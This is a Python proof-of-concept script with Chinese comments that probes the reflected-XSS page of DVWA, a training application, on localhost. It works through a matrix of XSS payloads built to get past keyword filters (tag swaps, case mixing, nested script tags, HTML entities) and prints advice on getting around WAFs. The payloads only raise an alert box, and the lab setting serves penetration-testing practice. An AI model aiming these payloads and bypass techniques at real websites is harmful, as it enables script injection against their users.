#!/usr/bin/env python
"""DVWA 反射型 XSS PoC —— 弹窗 alert('haha')。

只依赖 Python 标准库（不需要 requests、不需要 .venv），可单独拷走运行。
默认目标是本机 DVWA：http://127.0.0.1/vulnerabilities/xss_r/

用法:
    python poc_xss_alert.py
    python poc_xss_alert.py -l high
    python poc_xss_alert.py -c "PHPSESSID=xxxx"
    python poc_xss_alert.py --dry-run        # 只打印 URL，不发请求

它做三件事:
    1) 探针矩阵  —— 用良性标记测出「< > 是否放行 / 引号是否编码 / script 是否被删」
    2) payload 试射 —— 逐条检查是否原样反射（原样 = 浏览器会执行）
    3) 防火墙判别 —— 全部失败时区分 WAF 拦截 / 应用层过滤 / 编码转义 / 无注入点

payload 只调用 alert('haha')，不改页面、不读 cookie、不发外部请求。
"""

from __future__ import annotations

import argparse
import re
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

DEFAULT_TARGET = "http://127.0.0.1/vulnerabilities/xss_r/"
DEFAULT_COOKIE = "PHPSESSID=m2rf5dqfh939jj93nts9a96fi0"
PARAM = "name"
ALERT = "alert('haha')"

# 探针矩阵：先摸清过滤器的脾气，再决定用哪条 payload
PROBES = (
    ("plain", "DSHBASE123", "纯字母数字，确认反射点存在"),
    ("angles", "<b>DSH</b>", "< 和 > 是否放行"),
    ("quotes", "\"DSH'", "引号是否被编码"),
    ("script", "<script>DSH</script>", "script 关键字是否被拦"),
    ("handler", "<b onmouseover=DSH>", "事件属性是否被拦"),
)

PAYLOADS = (
    ("script", "<script>alert('haha')</script>", "最直接，无附加请求"),
    ("svg", "<svg onload=alert('haha')>", "不依赖 script 标签，三级别通吃"),
    ("details", "<details open ontoggle=alert('haha')>", "冷门事件"),
    ("script-case", "<ScRiPt>alert('haha')</ScRiPt>", "绕大小写敏感替换"),
    ("script-nest", "<scr<script>ipt>alert('haha')</script>", "绕 str_replace 嵌套还原"),
    ("svg-nospace", "<svg/onload=alert('haha')>", "无空格，绕按空格切词的 WAF"),
    ("img", '<img src=x onerror="alert(\'haha\')">', "额外请求 /x（404），无其它影响"),
    ("img-entity", '<img src=x onerror="&#97;lert(\'haha\')">', "HTML 实体绕关键字"),
)

WAF_HINTS = (
    "cloudflare", "sucuri", "mod_security", "modsecurity", "akamai",
    "incapsula", "imperva", "aws waf", "安全狗", "云锁", "waf", "拦截",
)


# --------------------------------------------------------------------------
# HTTP
# --------------------------------------------------------------------------
def build_opener():
    """显式禁用代理：本机回环走代理会被误判成连接失败。"""
    return urllib.request.build_opener(urllib.request.ProxyHandler({}))


def fetch(target: str, cookie: str, level: str, value: str, timeout: float = 20.0) -> dict:
    url = f"{target.split('?')[0]}?{urllib.parse.urlencode({PARAM: value})}"
    request = urllib.request.Request(url)
    request.add_header("Cookie", f"{cookie}; security={level}")
    request.add_header(
        "User-Agent",
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
        "(KHTML, like Gecko) Chrome/120.0 Safari/537.36",
    )
    request.add_header("Accept", "text/html,application/xhtml+xml,*/*;q=0.8")

    result = {
        "status": 0, "headers": {}, "body": b"", "url": url,
        "elapsed": 0.0, "error": "",
    }
    started = time.perf_counter()
    try:
        with build_opener().open(request, timeout=timeout) as response:
            result.update(
                status=response.status,
                headers=dict(response.headers),
                body=response.read(),
                url=response.geturl(),
            )
    except urllib.error.HTTPError as exc:
        result.update(
            status=exc.code, headers=dict(exc.headers), body=exc.read(), url=exc.url
        )
    except Exception as exc:                                # noqa: BLE001
        result["error"] = f"{type(exc).__name__}: {exc}"
    result["elapsed"] = round(time.perf_counter() - started, 3)
    return result


def decode_body(blob: bytes) -> str:
    for encoding in ("utf-8", "gbk", "latin-1"):
        try:
            return blob.decode(encoding)
        except UnicodeDecodeError:
            continue
    return blob.decode("utf-8", "replace")


def verbatim(body: bytes, value: str) -> bool:
    return value.encode("utf-8") in body


def context_of(body: bytes, value: str, span: int = 90) -> str:
    at = body.find(value.encode("utf-8"))
    if at < 0:
        return ""
    window = body[max(0, at - span):at + len(value) + span]
    return re.sub(r"\s+", " ", decode_body(window)).strip()


def looks_encoded(body: bytes, value: str) -> bool:
    tag = re.match(r"<\s*([A-Za-z0-9]+)", value)
    if tag and (b"&lt;" + tag.group(1).lower().encode()) in body.lower():
        return True
    return b"&lt;" in body and b"&gt;" in body and value.startswith("<")


def waf_signature(response: dict) -> str:
    headers = " ".join(str(v) for v in (response.get("headers") or {}).values()).lower()
    body = decode_body((response.get("body") or b"")[:4096]).lower()
    haystack = headers + " " + body
    for marker in WAF_HINTS:
        if marker in haystack:
            return marker
    return ""


def header_brief(response: dict) -> str:
    items = {str(k).lower(): str(v) for k, v in (response.get("headers") or {}).items()}
    wanted = ("server", "x-powered-by", "x-xss-protection",
              "content-security-policy", "cf-ray", "x-sucuri-id")
    parts = [f"{key}={items[key]}" for key in wanted if key in items]
    return ", ".join(parts) or "（无特征头）"


# --------------------------------------------------------------------------
# 主流程
# --------------------------------------------------------------------------
def main(argv: list[str] | None = None) -> int:
    parser = argparse.ArgumentParser(
        description="DVWA 反射型 XSS PoC：弹窗 alert('haha')（仅标准库）",
        formatter_class=argparse.ArgumentDefaultsHelpFormatter,
    )
    parser.add_argument("-t", "--target", default=DEFAULT_TARGET)
    parser.add_argument("-c", "--cookie", default=DEFAULT_COOKIE)
    parser.add_argument("-l", "--level", default="low", choices=["low", "medium", "high"])
    parser.add_argument("--timeout", type=float, default=20.0)
    parser.add_argument("--dry-run", action="store_true", help="只打印 URL，不发请求")
    args = parser.parse_args(argv)

    print("=" * 72)
    print("  DVWA 反射型 XSS PoC  ->  alert('haha')")
    print("=" * 72)
    print(f"  target : {args.target}")
    print(f"  level  : {args.level}")
    print(f"  param  : {PARAM}")
    print("-" * 72)

    if args.dry_run:
        for name, payload, note in PAYLOADS:
            url = f"{args.target.split('?')[0]}?{urllib.parse.urlencode({PARAM: payload})}"
            print(f"[{name}] {payload}")
            print(f"        {url}")
        return 0

    # ---- 1. 探针矩阵 ---------------------------------------------------
    print("[探针矩阵] 先用良性字符串摸清过滤器的行为")
    probe_state: dict[str, dict] = {}
    for name, value, purpose in PROBES:
        response = fetch(args.target, args.cookie, args.level, value, args.timeout)
        if response["error"]:
            print(f"  {name:<8} 网络层失败：{response['error']}")
            print("           -> 服务没起 / 端口不对 / 被防火墙 DROP 或 REJECT")
            return 3
        if "login.php" in (response.get("url") or ""):
            print(f"  {name:<8} 跳到了 login.php -> PHPSESSID 无效或已过期")
            print("           浏览器重新登录 DVWA，复制新的 PHPSESSID 用 -c 传入")
            return 2

        shown = verbatim(response["body"], value)
        encoded = looks_encoded(response["body"], value)
        verdict = "原样反射" if shown else ("被编码" if encoded else "消失/被删")
        probe_state[name] = {
            "ok": shown, "encoded": encoded,
            "status": response["status"], "size": len(response["body"]),
        }
        print(f"  {name:<8} HTTP {response['status']:<4} {verdict:<10} {purpose}")

    base = probe_state.get("plain", {})
    if not base.get("ok"):
        print()
        print(">>> 连纯字母都没有反射回来，说明这条反射链本身就是断的：")
        print("    - 参数名不是 name？用 -t 指定完整 URL")
        print("    - 级别是 impossible？该级别要 CSRF token，GET 拿不到")
        print("    - 会话失效？用 -c 传新的 PHPSESSID")
        return 1

    angles_ok = probe_state.get("angles", {}).get("ok", False)
    script_ok = probe_state.get("script", {}).get("ok", False)
    handler_ok = probe_state.get("handler", {}).get("ok", False)
    print()
    if angles_ok:
        print("  => < 和 > 可以原样输出，页面是原生 HTML 上下文，具备注入条件")
    else:
        print("  => < > 没能原样输出，标签被拦或被转义")
    if angles_ok and not script_ok:
        print("  => script 关键字被单独处理了：这是关键字黑名单，换标签即可")
    if angles_ok and not handler_ok:
        print("  => 事件属性被单独处理了：换事件名/换写法")
    print()

    # ---- 2. payload 试射 ----------------------------------------------
    print("[payload 试射] 原样反射 = 浏览器会执行")
    winner: tuple[str, str, str] | None = None
    for name, payload, note in PAYLOADS:
        response = fetch(args.target, args.cookie, args.level, payload, args.timeout)
        if response["error"]:
            print(f"  {name:<12} 网络层失败：{response['error']}")
            continue

        status = response["status"]
        reflected = verbatim(response["body"], payload)
        if reflected:
            print(f"  {name:<12} HTTP {status:<4} [可执行] {note}")
            if winner is None:
                winner = (name, payload, note)
        elif looks_encoded(response["body"], payload):
            print(f"  {name:<12} HTTP {status:<4} [已编码] {note}")
        elif ALERT.encode() in response["body"]:
            print(f"  {name:<12} HTTP {status:<4} [被删标签] alert 还在但标签没了")
        else:
            print(f"  {name:<12} HTTP {status:<4} [无反射] {note}")

    print()
    if winner:
        name, payload, note = winner
        url = f"{args.target.split('?')[0]}?{urllib.parse.urlencode({PARAM: payload})}"
        print("=" * 72)
        print("[+] PoC 成功：下面这个 URL 在浏览器里会弹出 alert('haha')")
        print("=" * 72)
        print(f"  payload : {payload}")
        print(f"  形态    : {name}（{note}）")
        print(f"  URL     : {url}")
        print()
        print("  验证方法：")
        print(f"    1. 浏览器先登录 DVWA，确认右下角 security 是 {args.level}")
        print("    2. 地址栏粘贴上面的 URL 回车")
        print("    3. 应看到标题为「127.0.0.1 显示」的弹窗，内容 haha")
        print("=" * 72)
        return 0

    # ---- 3. 防火墙 / 过滤判别 ------------------------------------------
    print("=" * 72)
    print("[!] 所有 payload 都没能原样反射，开始判别原因")
    print("=" * 72)
    worst = fetch(args.target, args.cookie, args.level,
                  "<script>alert('haha')</script><svg onload=alert('haha')>", args.timeout)
    baseline = fetch(args.target, args.cookie, args.level, "DSHBASE123", args.timeout)
    print(f"  注入请求状态码 : {worst['status']}")
    print(f"  注入请求长度   : {len(worst['body'])}B（基线 {len(baseline['body'])}B）")
    print(f"  注入请求耗时   : {worst['elapsed']}s（基线 {baseline['elapsed']}s）")
    print(f"  特征头         : {header_brief(worst)}")
    signature = waf_signature(worst)
    if signature:
        print(f"  命中 WAF 特征  : {signature}")
    print()

    if worst["status"] in (400, 403, 406, 418, 451, 501, 503):
        print(">>> 判定：WAF / 防火墙拦截（请求没进到 PHP）")
        print("    依据：含 < 的请求被单独拦了，状态码是典型拦截码")
        print("    绕过方向：HTML 实体（&#60;script&#62;）、大小写混写、")
        print("              换标签（svg/img/details）、换事件（onload/ontoggle）")
    elif signature:
        print(">>> 判定：WAF 拦截（响应里出现 WAF 特征）")
    elif probe_state.get("angles", {}).get("ok") and not script_ok:
        print(">>> 判定：应用层关键字黑名单（不是防火墙）")
        print("    依据：< > 能过，但 script / 事件属性被单独处理")
        print("    绕过方向：换标标签 <svg onload> <img onerror> <details ontoggle>")
    elif probe_state.get("angles", {}).get("encoded"):
        print(">>> 判定：输出被 HTML 编码（htmlspecialchars），不可执行")
        print("    依据：内容反射回来了，但 < 变成了 &lt;")
        print("    这不是绕过题，是防护到位，属正常结果")
    else:
        print(">>> 判定：未分类，请人工看响应体")
        print("    建议：把 -l 换成 low 复测；或把响应体存下来看参数被处理成了什么")

    return 1


if __name__ == "__main__":
    sys.exit(main())
